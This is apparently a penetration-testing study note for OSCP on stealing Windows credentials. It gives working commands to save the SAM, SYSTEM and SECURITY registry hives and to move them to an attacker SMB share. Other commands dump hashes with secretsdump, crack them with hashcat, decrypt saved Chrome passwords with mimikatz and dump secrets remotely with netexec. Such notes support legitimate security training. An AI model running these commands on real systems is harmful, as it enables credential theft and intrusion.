---
title: Attacking SAM, SYSTEM, AND SECURITY
type: note
permalink: oscp/techniques/password-cracking/attacking-sam-system-and-security
---

## Registry Hives

#### Three Types of Registry Hives
| Registry Hive   | Description                                                                                                                                                       |
| --------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `HKLM\SAM`      | Contains password hashes for local user accounts. These hashes can be extracted and cracked to reveal plaintext passwords.                                        |
| `HKLM\SYSTEM`   | Stores the system boot key, which is used to encrypt the SAM database. This key is required to decrypt the hashes.                                                |
| `HKLM\SECURITY` | Contains sensitive information used by the Local Security Authority (LSA), including cached domain credentials (DCC2), cleartext passwords, DPAPI keys, and more. |
- `reg.exe` can be used to back up the hives
- On a properly configured windows machine, it needs admin privileges

#### Using `reg.exe` to copy registry hives
```powershell
reg.exe save hklm\sam C:\sam.save
```

```powershell
reg.exe save hklm\system C:\system.save
```

```powershell
reg.exe save hklm\security C:\security.save
```

- To dump hashes of a local user, only `HKLM\SAM` and `HKLM\SYSTEM` are needed

#### Moving hives to SMB server

- Use impacket's `smbserver.py` to get move the registry hives from the target to attacking machine

#### 1) Create the SMB share using `smbserver.py`
```bash
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support <NAME TO GIVE SHARE> <WHERE TO SAVE SHARE LOCALLY>
```

#### 2) Move the hive copies to the share
```powershell
C:\> move sam.save \\10.10.15.16\CompData

C:\> move security.save \\10.10.15.16\CompData

C:\> move system.save \\10.10.15.16\CompData
```
- Shares should then be in the local machine machine as a `.save` file

---

## Hash dumping with `secretsdump`

#### 1) Find `secretsdump`
```bash
locate secretsdump
```

#### 2) Run the `secretsdump.py` script
```bash
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
```

---

## Cracking Hashes with Hashcat

```bash
sudo hashcat -m 1000 <HASHES>.txt <WORDLIST>
```

---

## DCC2 Hashes
- `hklm\security` contain domain logon info in the form of a *DCC2*d hash

#### Using hash cat
```bash
hashcat -m 2100 '$DCC2$10240#administrator#23d97555681813db79b2ade4b4a6ff25' /usr/share/wordlists/rockyou.txt
```

---

## DPAPI
- DPAPI is Data Protection Application Programming Interface
- DPAPI hashes are dumped from `hklm security`
- DPAPI is a set of APIs in Windows OS used to encryption/decryption of data blobs
- Impacket's `dpapi`, `mimikatz`, or `DonPAPI` can be used to decrypt the hashes
#### Applications that use DPAPI
| Applications                | Use of DPAPI                                                                                |
| --------------------------- | ------------------------------------------------------------------------------------------- |
| `Internet Explorer`         | Password form auto-completion data (username and password for saved sites).                 |
| `Google Chrome`             | Password form auto-completion data (username and password for saved sites).                 |
| `Outlook`                   | Passwords for email accounts.                                                               |
| `Remote Desktop Connection` | Saved credentials for connections to remote machines.                                       |
| `Credential Manager`        | Saved credentials for accessing shared resources, joining Wireless networks, VPNs and more. |

#### Decrypting using `mimikatz.exe`
#### 1) Launch `mimikatz`
```powershell
mimikatz.exe
```

#### 2) Decrypt Chrome Credentials
```powershell
mimikatz # dpapi::chrome /in:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data" /unprotect
```

---

## Remote Dumping

#### Dumping LSA secrets remotely
```bash
netexec smb <TARGET IP> --local-auth -u <USERNAME> -p <PASSWORD> --lsa
```

#### Dumping SAM Remotely
```bash
netexec smb <TARGET IP> --local-auth -u <USERNAME> -p <PASSWORD> --sam
```